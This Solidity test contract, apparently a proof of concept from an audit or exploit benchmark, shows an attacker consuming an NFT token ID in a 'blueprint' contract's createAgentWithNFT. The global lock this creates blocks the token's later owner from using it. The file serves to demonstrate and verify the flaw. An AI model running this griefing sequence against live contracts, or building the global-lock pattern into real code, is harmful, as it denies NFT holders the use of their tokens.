// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_434_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        address alice = address(0xA11CE1);
        address bob = address(0xB0B);
        address carol = address(0xCA201);
        _attacker(alice);
        _victim(bob);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(alice, 123);
        nft.mint(carol, 456);

        // Probe before: Carol uses a fresh token 456 under her own new project.
        bytes memory dataCarol = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("carol-project"), "proposal", address(0), "url", 456
        );
        vm.prank(carol);
        bool okBefore = _probe("createAgentWithNFT", address(blueprint), dataCarol);
        assertTrue(okBefore, "before probe failed");

        // Attacker Alice consumes token 123 (sets global nftTokenIdMap[123] = Pickup).
        vm.prank(alice);
        blueprint.createAgentWithNFT(keccak256("alice-project"), "proposal", address(0), "url", 123);

        // Simulate transfer of NFT 123 to Bob (mock overwrites owner).
        nft.mint(bob, 123);

        // Probe after: Bob, new owner, tries a brand-new project with token 123.
        bytes memory dataBob = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            keccak256("bob-project"), "proposal", address(0), "url", 123
        );
        vm.prank(bob);
        bool okAfter = _probe("createAgentWithNFT", address(blueprint), dataBob);
        assertFalse(okAfter, "Bob should be blocked by global tokenId lock");
    }
}
